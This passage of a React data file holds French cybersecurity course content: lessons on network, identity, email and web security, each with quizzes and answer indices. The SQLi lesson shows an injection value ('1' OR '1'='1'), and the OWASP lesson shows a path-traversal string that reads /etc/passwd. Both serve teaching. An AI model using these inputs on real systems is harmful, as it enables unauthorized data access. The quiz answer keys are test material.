import { useState, useEffect, useRef, useCallback, useMemo } from "react";
import api from "../api/axios";
import useDashboardBDD from "../hooks/useDashboardBDD";

/* ══════════════════════════════════════════════════════════════════════════════
   DATA — 6 Modules → 24 Cours (Niveau Intermédiaire Professionnel)
══════════════════════════════════════════════════════════════════════════════ */
const PARCOURS = [
  /* ────────────────────────────────────────────────────────────────────────
     MODULE 1 — Sécurité des réseaux
  ──────────────────────────────────────────────────────────────────────── */
  {
    id: 0, emoji: "🌐", title: "Sécurité des réseaux",
    sub: "Protocoles, menaces réseau et mécanismes de protection périmétrique",
    accent: "#22d3ee", accentDim: "rgba(34,211,238,0.08)", accentBorder: "rgba(34,211,238,0.20)",
    tag: "Network", xp: 120, color: "#22d3ee",
    sessions: [
      {
        id: "s0-0", title: "Comprendre les bases du réseau", badge: "🥉",
        description: "Fondamentaux TCP/IP, adressage et protocoles essentiels pour la sécurité réseau.",
        cours: [
          {
            id: "c0-0-0", type: "video", title: "TCP/IP et modèle OSI en cybersécurité", duration: "7 min",
            videoUrl: "https://www.youtube.com/embed/3b_D8OAzHwI",
            description: "Comprendre les couches réseau et les vecteurs d'attaque associés à chaque niveau.",
            quiz: [
              { q: "Le modèle OSI comporte combien de couches ?", opts: ["4", "5", "7", "9"], a: 2 },
              { q: "Le protocole TCP garantit :", opts: ["La rapidité de transmission", "La livraison fiable des données", "L'anonymat des échanges", "Le chiffrement des paquets"], a: 1 },
            ],
          },
          {
            id: "c0-0-1", type: "text", title: "IP, DNS et protocoles critiques", duration: "6 min",
            content: [
              { heading: "Adressage IP et sous-réseaux", detail: "IPv4 (32 bits) et IPv6 (128 bits) identifient chaque hôte sur le réseau. La segmentation en sous-réseaux (VLSM/CIDR) limite la propagation des attaques : un attaquant compromettant un segment ne peut pas atteindre directement les autres. VLAN : isolation logique au niveau L2 — fondamental pour la défense en profondeur." },
              { heading: "DNS : vecteur d'attaque sous-estimé", detail: "Le DNS (Domain Name System) traduit les noms de domaine en adresses IP. Attaques DNS : DNS Spoofing/Cache Poisoning (fausses réponses DNS), DNS Tunneling (exfiltration de données dans les requêtes DNS), DNS Hijacking (redirection vers serveurs malveillants). DNSSEC signe cryptographiquement les enregistrements DNS pour prévenir le spoofing." },
              { heading: "Protocoles à risque : Telnet, FTP, HTTP", detail: "Ces protocoles transmettent les données en clair — toute capture réseau expose les credentials. À remplacer systématiquement par SSH (remplace Telnet/rsh), SFTP/SCP/FTPS (remplace FTP), HTTPS/TLS (remplace HTTP). Audit réseau : identifier et éliminer ces protocoles legacy dans l'infrastructure." },
            ],
            quiz: [
              { q: "Le DNS Spoofing permet à l'attaquant de :", opts: ["Surcharger le serveur DNS", "Renvoyer de fausses réponses DNS pour rediriger le trafic", "Chiffrer les requêtes DNS", "Bloquer les résolutions DNS"], a: 1 },
              { q: "Quel protocole remplace Telnet pour l'administration sécurisée ?", opts: ["FTP", "HTTP", "SSH", "SMTP"], a: 2 },
            ],
          },
        ],
      },
      {
        id: "s0-1", title: "Les attaques réseau courantes", badge: "🥈",
        description: "MITM, sniffing, ARP poisoning : comprendre les attaques pour mieux les contrer.",
        cours: [
          {
            id: "c0-1-0", type: "video", title: "Man-in-the-Middle et attaques réseau", duration: "8 min",
            videoUrl: "https://www.youtube.com/embed/aEmXedw7FUo",
            description: "Démonstration des principales attaques réseau : interception, modification et replay d'échanges.",
            quiz: [
              { q: "L'ARP Poisoning permet de :", opts: ["Bloquer l'accès au réseau", "Associer l'adresse MAC de l'attaquant à l'IP d'une victime", "Chiffrer les communications", "Scanner les ports ouverts"], a: 1 },
              { q: "Wireshark est utilisé pour :", opts: ["Bloquer les attaques", "Capturer et analyser le trafic réseau", "Chiffrer les paquets", "Gérer les pare-feux"], a: 1 },
            ],
          },
          {
            id: "c0-1-1", type: "text", title: "Sniffing, MITM et replay attacks", duration: "7 min",
            content: [
              { heading: "Packet Sniffing — capture passive", detail: "Un sniffer (Wireshark, tcpdump) capture tous les paquets transitant sur le réseau. En mode promiscuous, la carte réseau accepte tous les paquets, pas seulement les siens. Contre-mesures : chiffrement TLS/IPSec sur tous les flux, HTTPS enforcing (HSTS), segmentation réseau (les VLANs limitent la portée du sniffing)." },
              { heading: "Man-in-the-Middle (MitM)", detail: "L'attaquant s'interpose entre deux hôtes : SSL Stripping (dégrade HTTPS vers HTTP), ARP Poisoning (empoisonnement des tables ARP pour rediriger le trafic), BGP Hijacking (détournement de routes à l'échelle internet). Détection : surveillance des tables ARP (Dynamic ARP Inspection sur les switches), certificats SSL/TLS avec certificate pinning." },
              { heading: "Replay Attack et Session Hijacking", detail: "Replay attack : l'attaquant capture un paquet d'authentification légitime et le réutilise plus tard. Contre-mesure : timestamps et nonces dans les protocoles (TLS, OAuth). Session Hijacking : vol du token de session (cookie) pour usurper une session authentifiée. Contre-mesures : HttpOnly + Secure + SameSite sur les cookies, régénération du session ID après authentification." },
            ],
            quiz: [
              { q: "SSL Stripping consiste à :", opts: ["Chiffrer le trafic SSL", "Dégrader une connexion HTTPS vers HTTP non chiffré", "Supprimer les certificats SSL expirés", "Bloquer les connexions SSL"], a: 1 },
              { q: "HSTS protège contre :", opts: ["Les injections SQL", "Le SSL Stripping en forçant HTTPS", "Les attaques DDoS", "Le phishing"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s0-2", title: "Pare-feu et IDS/IPS", badge: "🥇",
        description: "Architecture et configuration des solutions de protection périmétrique.",
        cours: [
          {
            id: "c0-2-0", type: "text", title: "Architectures pare-feu et Next-Gen Firewall", duration: "7 min",
            content: [
              { heading: "Évolution des pare-feux : stateful vs NGFW", detail: "Pare-feu stateless (filtrage de paquets) : examine chaque paquet indépendamment sur critères IP/port. Pare-feu stateful : maintient une table d'état des connexions, bloque les paquets hors séquence. NGFW (Next-Generation Firewall) : inspection applicative (L7), DPI (Deep Packet Inspection), intégration IPS, filtrage URL, SSL inspection, threat intelligence. Solutions : Palo Alto, Fortinet, Check Point." },
              { heading: "IDS vs IPS", detail: "IDS (Intrusion Detection System) : détecte et alerte sur les activités suspectes — passif, ne bloque pas. IPS (Intrusion Prevention System) : détecte ET bloque en temps réel — actif, peut générer des faux positifs. Modes de détection : signatures (patterns connus), anomalie (déviation du comportement normal), heuristique. Snort, Suricata (open-source) ; Cisco Firepower, Palo Alto IPS (enterprise)." },
              { heading: "DMZ et segmentation réseau", detail: "La DMZ (Demilitarized Zone) isole les serveurs accessibles depuis internet (web, mail, DNS) du réseau interne. Architecture typique : Internet → Firewall externe → DMZ → Firewall interne → LAN interne. Zero Trust : ne plus faire confiance au réseau interne — chaque accès est vérifié même depuis l'intérieur." },
            ],
            quiz: [
              { q: "Un IPS diffère d'un IDS en ce qu'il :", opts: ["Ne détecte que les virus", "Bloque activement les menaces en temps réel", "Analyse uniquement le trafic entrant", "Est moins précis qu'un IDS"], a: 1 },
              { q: "La DMZ sert à :", opts: ["Chiffrer les communications internes", "Isoler les serveurs publics du réseau interne", "Gérer les mots de passe", "Surveiller les emails"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s0-3", title: "Sécuriser un réseau Wi-Fi professionnel", badge: "⭐",
        description: "Protocoles, segmentation et bonnes pratiques pour les réseaux sans fil d'entreprise.",
        cours: [
          {
            id: "c0-3-0", type: "text", title: "WPA3, 802.1X et architecture Wi-Fi sécurisée", duration: "6 min",
            content: [
              { heading: "WPA2 vs WPA3 : évolutions de sécurité", detail: "WPA2-Enterprise (802.1X + RADIUS) : chaque utilisateur s'authentifie avec ses propres credentials — pas de clé pré-partagée (PSK) commune. Compromission d'un poste ne compromet pas tous les autres. WPA3 : SAE (Simultaneous Authentication of Equals) remplace le 4-way handshake de WPA2, résistant aux attaques offline par dictionnaire. WPA3-Enterprise renforce avec chiffrement 192 bits." },
              { heading: "Segmentation Wi-Fi : SSID multiples et VLAN", detail: "Bonnes pratiques entreprise : SSID corp (employés, 802.1X) sur VLAN interne sécurisé. SSID guest (visiteurs) sur VLAN isolé avec accès internet uniquement — pas d'accès au réseau interne. SSID IoT (objets connectés) sur VLAN dédié et isolé. Contrôleur Wi-Fi centralisé (Cisco Catalyst, Aruba, UniFi) pour la gestion et la supervision." },
              { heading: "Attaques Wi-Fi spécifiques et détection", detail: "Rogue AP (Evil Twin) : faux point d'accès usurpant le SSID légitime. Détection par WIDS (Wireless Intrusion Detection System). Deauthentication flooding : attaque DoS envoyant des trames de déauthentification (802.11w protège contre ce vecteur). Mesures : monitoring continu du spectre RF, geofencing des SSID, désactivation des protocoles Wi-Fi obsolètes (WEP, WPA-TKIP)." },
            ],
            quiz: [
              { q: "WPA2-Enterprise utilise quel mécanisme d'authentification ?", opts: ["Un mot de passe partagé (PSK)", "802.1X avec un serveur RADIUS", "Un certificat auto-signé", "Le protocole WEP amélioré"], a: 1 },
              { q: "La segmentation VLAN du Wi-Fi guest vise à :", opts: ["Accélérer la connexion des visiteurs", "Isoler les visiteurs du réseau interne de l'entreprise", "Augmenter la bande passante", "Chiffrer les données des visiteurs"], a: 1 },
            ],
          },
        ],
      },
    ],
  },

  /* ────────────────────────────────────────────────────────────────────────
     MODULE 2 — Gestion des accès et identités
  ──────────────────────────────────────────────────────────────────────── */
  {
    id: 1, emoji: "🔑", title: "Gestion des accès et identités",
    sub: "IAM, contrôle d'accès et gestion des privilèges en entreprise",
    accent: "#a78bfa", accentDim: "rgba(167,139,250,0.08)", accentBorder: "rgba(167,139,250,0.20)",
    tag: "IAM", xp: 110, color: "#a78bfa",
    sessions: [
      {
        id: "s1-0", title: "Contrôle d'accès RBAC et ABAC", badge: "🥉",
        description: "Modèles de contrôle d'accès et leur implémentation en contexte entreprise.",
        cours: [
          {
            id: "c1-0-0", type: "text", title: "RBAC, ABAC, MAC et DAC", duration: "7 min",
            content: [
              { heading: "RBAC — Role-Based Access Control", detail: "Les permissions sont attribuées à des rôles, et les utilisateurs sont assignés à des rôles. Exemple : rôle 'Analyste SOC' donne accès en lecture aux logs, pas aux configurations réseau. Avantages : gestion simplifiée, cohérence, facilité d'audit. Implémentation : Active Directory groups, AWS IAM roles, Azure RBAC." },
              { heading: "ABAC — Attribute-Based Access Control", detail: "Les décisions d'accès sont basées sur des attributs (utilisateur, ressource, environnement, heure). Exemple de politique ABAC : 'un médecin peut accéder aux dossiers patients de son service, entre 8h et 20h, depuis le réseau hospitalier uniquement'. Plus flexible que RBAC mais plus complexe à administrer. Utilisé pour les environnements Zero Trust." },
              { heading: "MAC et DAC", detail: "MAC (Mandatory Access Control) : le système impose les règles d'accès selon des étiquettes de classification (Confidentiel, Secret). Utilisé dans les environnements gouvernementaux et militaires. DAC (Discretionary Access Control) : le propriétaire de la ressource contrôle les accès (modèle UNIX/Windows NTFS). Moins sécurisé — un utilisateur peut accidentellement partager des données sensibles." },
            ],
            quiz: [
              { q: "Dans RBAC, les permissions sont attribuées à :", opts: ["Chaque utilisateur individuellement", "Des rôles, auxquels les utilisateurs sont assignés", "Des groupes d'IP", "Des ressources"], a: 1 },
              { q: "ABAC permet de prendre des décisions d'accès basées sur :", opts: ["Uniquement le rôle de l'utilisateur", "Des attributs multiples : utilisateur, ressource, contexte", "L'adresse IP uniquement", "La date de création du compte"], a: 1 },
            ],
          },
          {
            id: "c1-0-1", type: "text", title: "Implémentation pratique du contrôle d'accès", duration: "5 min",
            content: [
              { heading: "Matrice des droits et séparation des tâches", detail: "La matrice des droits (ou matrice RACI pour les accès) documente qui a accès à quoi. Séparation des tâches (SoD — Segregation of Duties) : aucune personne ne doit avoir suffisamment de droits pour accomplir seule une opération critique (ex : la même personne ne peut pas créer ET approuver un virement). Contrôle compensatoire si SoD impossible : supervision renforcée, journalisation." },
              { heading: "Revue périodique des accès (Access Review)", detail: "Les droits d'accès doivent être révisés régulièrement (trimestriel pour les comptes privilégiés, semestriel pour les comptes standards). Processus : le manager valide ou révoque les accès de son équipe. Départs : révocation immédiate dans les 24h. Transferts internes : révocation des anciens droits + attribution des nouveaux." },
            ],
            quiz: [
              { q: "La séparation des tâches (SoD) vise à :", opts: ["Accélérer les processus métier", "Éviter qu'une seule personne contrôle toute une opération critique", "Réduire le nombre d'utilisateurs", "Simplifier la gestion des droits"], a: 1 },
              { q: "La revue périodique des accès permet de :", opts: ["Augmenter les droits des utilisateurs", "Détecter et révoquer les accès non justifiés", "Créer de nouveaux comptes", "Chiffrer les données"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s1-1", title: "Gestion des comptes utilisateurs en entreprise", badge: "🥈",
        description: "Cycle de vie des comptes, provisioning et procédures de sécurité.",
        cours: [
          {
            id: "c1-1-0", type: "text", title: "Cycle de vie des identités et provisioning", duration: "6 min",
            content: [
              { heading: "Onboarding, transfert, départ : procédures critiques", detail: "Onboarding : création du compte AD/LDAP, attribution des droits minimum (least privilege), remise de la charte informatique. Transfert interne : révocation des droits du poste précédent, attribution des droits du nouveau poste — ne jamais cumuler les anciens et nouveaux droits. Départ (offboarding) : désactivation immédiate du compte (<24h), révocation des accès VPN/cloud/SaaS, récupération du matériel, transfert des données professionnelles." },
              { heading: "Comptes orphelins et comptes de service", detail: "Comptes orphelins : comptes actifs sans propriétaire identifié (ex-employés, sous-traitants) — vecteur d'attaque privilégié. Audit régulier : désactivation des comptes inactifs depuis 30 jours, suppression après 90 jours. Comptes de service : utilisés par les applications, jamais interactifs. Utiliser des MSA (Managed Service Accounts) sous Windows pour une rotation automatique des mots de passe." },
              { heading: "Active Directory et LDAP sécurisé", detail: "AD est le référentiel d'identités central en entreprise Windows. Hardening AD : désactiver les comptes Guest et Administrateur par défaut, activer l'audit des connexions (Event ID 4624/4625), utiliser des GPO pour enforcer les politiques de mot de passe. LDAPS (LDAP over TLS) : chiffrer les requêtes LDAP pour éviter l'interception des credentials." },
            ],
            quiz: [
              { q: "Lors du départ d'un employé, le compte AD doit être désactivé dans :", opts: ["30 jours", "7 jours", "72 heures", "Moins de 24 heures"], a: 3 },
              { q: "Un compte orphelin est :", opts: ["Un compte administrateur", "Un compte actif sans propriétaire identifié", "Un compte créé pour les tests", "Un compte invité"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s1-2", title: "Principe du moindre privilège", badge: "🥇",
        description: "Application concrète du least privilege et gestion des accès privilégiés (PAM).",
        cours: [
          {
            id: "c1-2-0", type: "text", title: "Least Privilege et gestion PAM", duration: "7 min",
            content: [
              { heading: "Just-In-Time (JIT) et Just-Enough-Access (JEA)", detail: "JIT Access : les droits privilégiés sont accordés uniquement quand nécessaire, pour une durée limitée (ex : 2h pour une intervention), puis révoqués automatiquement. JEA : l'administrateur ne reçoit que les permissions nécessaires à sa tâche spécifique, pas les droits admin complets. Implémentation : CyberArk, BeyondTrust, Microsoft PIM (Privileged Identity Management)." },
              { heading: "PAM — Privileged Access Management", detail: "Les comptes privilégiés (admin local, domain admin, root) sont les cibles prioritaires des attaquants. PAM isole ces comptes dans un coffre-fort sécurisé : password vaulting (rotation automatique des mots de passe), session recording (enregistrement des sessions admin pour audit), dual control (deux personnes requises pour les accès ultra-sensibles)." },
              { heading: "Application pratique : règle du compte standard", detail: "Règle fondamentale : travailler au quotidien avec un compte standard, jamais avec un compte admin. Pour les tâches d'administration : utiliser un compte admin dédié distinct du compte quotidien (admin@domain.com vs user@domain.com). Sur Linux : sudo avec journalisation plutôt que connexion directe root." },
            ],
            quiz: [
              { q: "JIT Access consiste à :", opts: ["Donner tous les droits admin en permanence", "Accorder des droits privilégiés temporaires selon le besoin", "Créer des comptes à usage unique", "Supprimer les comptes inactifs"], a: 1 },
              { q: "Le PAM (Privileged Access Management) permet notamment :", opts: ["De gérer les mots de passe utilisateurs standards", "L'enregistrement des sessions admin et la rotation automatique des MDP", "De créer des VPN sécurisés", "De chiffrer les emails"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s1-3", title: "Gestion des identités numériques (IAM)", badge: "⭐",
        description: "Solutions IAM d'entreprise, SSO, fédération d'identités et Zero Trust Identity.",
        cours: [
          {
            id: "c1-3-0", type: "text", title: "IAM, SSO et fédération d'identités", duration: "7 min",
            content: [
              { heading: "SSO — Single Sign-On", detail: "SSO permet à un utilisateur de s'authentifier une seule fois pour accéder à toutes les applications autorisées. Protocoles : SAML 2.0 (fédération inter-organisations), OAuth 2.0 (autorisation déléguée pour APIs), OpenID Connect (couche d'authentification sur OAuth 2.0). Solutions : Okta, Azure AD, Ping Identity. Risque SSO : si l'identité est compromise, tous les accès le sont — impératif de coupler avec MFA fort." },
              { heading: "SCIM et provisioning automatique", detail: "SCIM (System for Cross-domain Identity Management) automatise le provisioning/déprovisioning entre le référentiel d'identités (AD, Okta) et les applications SaaS (Salesforce, ServiceNow, GitHub). Un départ employé dans AD déclenche automatiquement la désactivation dans toutes les applications liées — élimine les comptes orphelins dans les SaaS." },
              { heading: "Zero Trust Identity", detail: "Principes Zero Trust appliqués aux identités : vérifier explicitement (MFA, analyse de risque contextuel — device, localisation, comportement), accorder le minimum de droits (RBAC/ABAC), supposer la compromission (surveillance continue, détection d'anomalies comportementales via UEBA). Solutions : Microsoft Entra ID (ex Azure AD), CrowdStrike Identity, SentinelOne Identity." },
            ],
            quiz: [
              { q: "SCIM est utilisé pour :", opts: ["Chiffrer les communications", "Automatiser le provisioning d'identités entre systèmes", "Gérer les certificats SSL", "Configurer les pare-feux"], a: 1 },
              { q: "Le principal risque du SSO est :", opts: ["La lenteur des authentifications", "La compromission d'une identité donne accès à tous les services liés", "La complexité de configuration", "L'incompatibilité avec MFA"], a: 1 },
            ],
          },
        ],
      },
    ],
  },

  /* ────────────────────────────────────────────────────────────────────────
     MODULE 3 — Sécurité des emails professionnels
  ──────────────────────────────────────────────────────────────────────── */
  {
    id: 2, emoji: "📧", title: "Sécurité des emails professionnels",
    sub: "BEC, analyse forensique des emails et protection des messageries",
    accent: "#f97316", accentDim: "rgba(249,115,22,0.08)", accentBorder: "rgba(249,115,22,0.20)",
    tag: "Email Sec.", xp: 100, color: "#f97316",
    sessions: [
      {
        id: "s2-0", title: "Les attaques BEC", badge: "🥉",
        description: "Business Email Compromise : mécanismes, variantes et coût pour les entreprises.",
        cours: [
          {
            id: "c2-0-0", type: "video", title: "Business Email Compromise — FBI IC3", duration: "6 min",
            videoUrl: "https://www.youtube.com/embed/XBkzBrXlle0",
            description: "Analyse des attaques BEC : techniques utilisées, secteurs ciblés et pertes financières mondiales.",
            quiz: [
              { q: "Le BEC cible principalement :", opts: ["Les serveurs web", "Les dirigeants et équipes financières pour des virements frauduleux", "Les bases de données", "Les équipements réseau"], a: 1 },
              { q: "La fraude au président est une variante de :", opts: ["Ransomware", "DDoS", "Business Email Compromise (BEC)", "SQL Injection"], a: 2 },
            ],
          },
          {
            id: "c2-0-1", type: "text", title: "Anatomie et variantes BEC", duration: "7 min",
            content: [
              { heading: "Variantes BEC les plus courantes", detail: "CEO Fraud / Fraude au président : usurpation du PDG pour demander un virement urgent et confidentiel au DAF. Vendor Email Compromise : compromission du compte email d'un fournisseur légitime pour modifier les coordonnées bancaires. W2 Scam : usurpation RH pour obtenir les fiches de paie des employés. Real Estate BEC : interception des transactions immobilières pour détourner les fonds vers un compte contrôlé par l'attaquant." },
              { heading: "Techniques d'usurpation d'identité email", detail: "Domain spoofing : envoi depuis un domaine visuellement similaire (paypa1.com, microsoft-security.com). Look-alike domains : enregistrement de domaines quasi-identiques via Unicode homoglyphs. Email display name spoofing : afficher 'Jean Martin <attaquant@gmail.com>' — le nom affiché est légitime mais l'adresse ne l'est pas. Compromission réelle : accès au compte email légitime via phishing ou credential stuffing (le cas BEC le plus dangereux)." },
              { heading: "Indicateurs de compromission (IoC) BEC", detail: "Red flags opérationnels : demandes urgentes hors procédure normale, demande de confidentialité ('n'en parle à personne'), changement de coordonnées bancaires par email, pression temporelle, canal de communication inhabituel. Contre-mesure principale : vérification téléphonique systématique pour tout changement de virement ou de coordonnées bancaires — via un numéro préenregistré, jamais celui fourni dans l'email suspect." },
            ],
            quiz: [
              { q: "Lors d'une demande de changement de RIB par email, la meilleure réaction est :", opts: ["Effectuer le changement si l'email semble légitime", "Rappeler le fournisseur sur son numéro habituel enregistré pour vérifier", "Demander confirmation par email", "Vérifier uniquement l'adresse email de l'expéditeur"], a: 1 },
              { q: "Le display name spoofing consiste à :", opts: ["Créer un faux domaine", "Afficher un nom légitime avec une vraie adresse frauduleuse", "Envoyer des emails en masse", "Infecter le serveur mail"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s2-1", title: "Analyse d'un email suspect", badge: "🥈",
        description: "Méthodologie d'analyse forensique des emails et outils d'investigation.",
        cours: [
          {
            id: "c2-1-0", type: "text", title: "Analyse des en-têtes et authentification email", duration: "7 min",
            content: [
              { heading: "SPF, DKIM et DMARC : la triade anti-spoofing", detail: "SPF (Sender Policy Framework) : enregistrement DNS qui liste les serveurs autorisés à envoyer pour ce domaine. DKIM (DomainKeys Identified Mail) : signature cryptographique ajoutée aux emails — vérifiable par le destinataire. DMARC (Domain-based Message Authentication) : définit la politique en cas d'échec SPF/DKIM (none/quarantine/reject) et génère des rapports. Configuration recommandée : SPF strict (-all), DKIM avec clé RSA 2048 bits, DMARC p=reject." },
              { heading: "Analyse des en-têtes email", detail: "Les en-têtes email contiennent le chemin complet du message. Champs clés : 'Received' (chemin de transit — lire de bas en haut), 'From' vs 'Return-Path' (divergence = suspect), 'Authentication-Results' (résultats SPF/DKIM/DMARC), 'X-Originating-IP' (IP d'origine). Outils : Google Admin Toolbox Message Header Analyzer, MxToolbox Email Header Analyzer." },
              { heading: "Indicateurs techniques de phishing", detail: "Analyse URL : survoler les liens (ne pas cliquer) et vérifier l'URL réelle, utiliser URLScan.io ou VirusTotal pour analyse sandbox. Pièces jointes : hash SHA256 de la pièce jointe → vérification sur VirusTotal. En-tête Reply-To différent du From : technique classique pour rediriger les réponses vers l'attaquant. Scores X-Spam : Spamassassin et outils similaires scorent les emails sur de nombreux critères." },
            ],
            quiz: [
              { q: "DMARC p=reject signifie :", opts: ["Accepter tous les emails", "Rejeter les emails qui échouent SPF et DKIM", "Mettre en quarantaine les emails suspects", "Ne rien faire en cas d'échec"], a: 1 },
              { q: "Pour analyser un email suspect, on lit les en-têtes 'Received' dans quel ordre ?", opts: ["De haut en bas", "Dans n'importe quel ordre", "De bas en haut", "Uniquement le premier"], a: 2 },
            ],
          },
        ],
      },
      {
        id: "s2-2", title: "Pièces jointes malveillantes", badge: "🥇",
        description: "Techniques de dissimulation de malwares dans les pièces jointes et contre-mesures.",
        cours: [
          {
            id: "c2-2-0", type: "text", title: "Vecteurs malveillants dans les pièces jointes", duration: "6 min",
            content: [
              { heading: "Types de pièces jointes dangereuses", detail: "Macros Office (doc/xls/ppt) : le vecteur historique le plus utilisé. Les macros VBA permettent l'exécution de code arbitraire. Politique : désactiver les macros par défaut (GPO), n'autoriser que les macros signées. LNK files (raccourcis Windows) : peuvent exécuter des commandes PowerShell dissimulées. HTML/HTM : HTML smuggling (code malveillant encodé en Base64 dans le HTML, décodé par le navigateur). ISO/IMG : contournent les protections Mark-of-the-Web (MOTW)." },
              { heading: "Techniques d'évasion antivirale", detail: "Les attaquants sophistiqués contournent les AV traditionnels : code polymorphique (se modifie à chaque exécution), chiffrement du payload (déchiffré à l'exécution), living-off-the-land (utilise des outils légitimes Windows comme PowerShell, WMI, certutil). C'est pourquoi les EDR comportementaux (CrowdStrike, SentinelOne) sont devenus indispensables." },
              { heading: "Sandboxing et analyse dynamique", detail: "Une sandbox exécute les pièces jointes dans un environnement isolé pour observer leur comportement. Solutions : Any.run (interactive), Cuckoo Sandbox (open-source), Microsoft Defender for Office 365 (Safe Attachments), Proofpoint TAP. Étapes d'analyse : soumission → exécution → observation réseau/système → verdict. Contre-mesure entreprise : Secure Email Gateway (SEG) avec sandbox avant livraison." },
            ],
            quiz: [
              { q: "HTML Smuggling consiste à :", opts: ["Envoyer des emails via HTML", "Encoder un payload malveillant en Base64 dans un fichier HTML", "Bloquer les emails HTML", "Analyser les pièces jointes HTML"], a: 1 },
              { q: "Une sandbox email permet de :", opts: ["Chiffrer les emails avant envoi", "Exécuter les pièces jointes dans un environnement isolé pour détecter les malwares", "Classer les emails par priorité", "Compresser les pièces jointes"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s2-3", title: "Bonnes pratiques de sécurité email", badge: "⭐",
        description: "Architecture Secure Email Gateway et politiques de messagerie sécurisée.",
        cours: [
          {
            id: "c2-3-0", type: "text", title: "Secure Email Gateway et politiques email", duration: "5 min",
            content: [
              { heading: "Architecture SEG (Secure Email Gateway)", detail: "Un SEG s'interpose entre internet et le serveur mail interne. Fonctions : filtrage anti-spam et anti-phishing, analyse antivirus des pièces jointes, sandboxing avancé, filtrage DLP (prévention des fuites de données sortantes), archivage légal. Solutions : Proofpoint Email Security, Mimecast, Microsoft Defender for Office 365, Cisco Email Security." },
              { heading: "Chiffrement des emails : S/MIME et PGP", detail: "S/MIME (Secure/Multipurpose Internet Mail Extensions) : chiffrement et signature numérique basés sur les certificats X.509 — intégré nativement dans Outlook. PGP (Pretty Good Privacy) : système de clés asymétriques, très utilisé dans les échanges open-source et journalisme. Cas d'usage enterprise : emails contenant des données RH, financières ou contractuelles sensibles." },
              { heading: "Politiques et formation anti-phishing", detail: "Politique technique : bannière [EXTERNE] sur tous les emails provenant d'internet, désactivation du chargement automatique des images (tracking pixels), rapports DMARC analysés mensuellement. Formation : campagnes de simulation de phishing (GoPhish, KnowBe4) — mesurer le taux de clics, former les employés ayant cliqué. Indicateur clé : taux de clics sur simulations phishing < 5%." },
            ],
            quiz: [
              { q: "Un SEG (Secure Email Gateway) protège principalement contre :", opts: ["Les attaques DDoS", "Le spam, phishing et malwares dans les emails entrants et sortants", "Les intrusions réseau", "Les vulnérabilités des applications web"], a: 1 },
              { q: "S/MIME permet de :", opts: ["Accélérer l'envoi d'emails", "Chiffrer et signer numériquement les emails", "Filtrer les spams", "Gérer les listes de diffusion"], a: 1 },
            ],
          },
        ],
      },
    ],
  },

  /* ────────────────────────────────────────────────────────────────────────
     MODULE 4 — Sécurité des applications web
  ──────────────────────────────────────────────────────────────────────── */
  {
    id: 3, emoji: "🕸️", title: "Sécurité des applications web",
    sub: "OWASP Top 10, vulnérabilités courantes et développement sécurisé",
    accent: "#f87171", accentDim: "rgba(248,113,113,0.08)", accentBorder: "rgba(248,113,113,0.20)",
    tag: "AppSec", xp: 120, color: "#f87171",
    sessions: [
      {
        id: "s3-0", title: "Introduction aux vulnérabilités web", badge: "🥉",
        description: "OWASP Top 10 2021 : panorama des risques critiques des applications web.",
        cours: [
          {
            id: "c3-0-0", type: "video", title: "OWASP Top 10 expliqué", duration: "8 min",
            videoUrl: "https://www.youtube.com/embed/gqI7TqDknGI",
            description: "Présentation des 10 risques les plus critiques des applications web selon l'OWASP 2021.",
            quiz: [
              { q: "OWASP A01:2021 (Broken Access Control) signifie :", opts: ["Des mots de passe faibles", "Des contrôles d'accès incorrectement implémentés", "Des injections SQL", "Des sessions non sécurisées"], a: 1 },
              { q: "OWASP est :", opts: ["Un outil de scan de vulnérabilités", "Une organisation définissant les standards de sécurité web", "Un langage de programmation sécurisé", "Un protocole réseau"], a: 1 },
            ],
          },
          {
            id: "c3-0-1", type: "text", title: "Les risques OWASP Top 10 2021", duration: "8 min",
            content: [
              { heading: "A01 — Broken Access Control (1er risque)", detail: "Le contrôle d'accès mal implémenté permet à des utilisateurs d'accéder à des ressources non autorisées. Exemples : IDOR (Insecure Direct Object Reference — modifier l'ID dans l'URL pour accéder aux données d'un autre utilisateur), path traversal (../../../etc/passwd), élévation de privilèges (accès admin sans être admin). 94% des applications testées présentent une forme de Broken Access Control." },
              { heading: "A02 Cryptographic Failures, A03 Injection", detail: "A02 Cryptographic Failures (ex-Sensitive Data Exposure) : données sensibles non chiffrées ou chiffrement faible (MD5, SHA1 pour les mots de passe, TLS 1.0/1.1). A03 Injection (SQL, NoSQL, LDAP, OS) : l'application exécute des données non validées comme du code. IDOR et injections représentent les vecteurs les plus fréquents dans les bug bounty programs." },
              { heading: "A07 XSS, A09 Logging Failures, A10 SSRF", detail: "A07 XSS (Cross-Site Scripting) : injection de scripts malveillants dans des pages vues par d'autres utilisateurs — vol de cookies, defacement, redirection. A09 Security Logging Failures : absence de logs des événements de sécurité — impossible de détecter et investiguer les incidents. A10 SSRF (Server-Side Request Forgery) : forcer le serveur à effectuer des requêtes vers des ressources internes non exposées." },
            ],
            quiz: [
              { q: "L'IDOR (Insecure Direct Object Reference) permet :", opts: ["D'injecter du SQL", "D'accéder aux données d'autres utilisateurs en modifiant un ID dans l'URL", "De voler des cookies", "De forger des requêtes"], a: 1 },
              { q: "SSRF (Server-Side Request Forgery) force :", opts: ["L'utilisateur à visiter un lien malveillant", "Le serveur à effectuer des requêtes vers des ressources internes", "L'injection de scripts dans les pages", "Le vol des sessions utilisateurs"], a: 1 },
            ],
          },
        ],
      },
      {
        id: "s3-1", title: "Injection SQL", badge: "🥈",
        description: "Comprendre et prévenir les injections SQL — vecteur d'attaque critique.",
        cours: [
          {
            id: "c3-1-0", type: "text", title: "SQLi : mécanismes et prévention", duration: "7 min",
            content: [
              { heading: "Comprendre l'injection SQL", detail: "SQLi exploite une application qui construit des requêtes SQL en concaténant des entrées utilisateur non validées. Exemple simple : `SELECT * FROM users WHERE id = '` + userInput + `'`. Si userInput = `1' OR '1'='1`, la requête retourne tous les utilisateurs. Types : In-band (error-based, union-based), Blind (boolean-based, time-based), Out-of-band." },
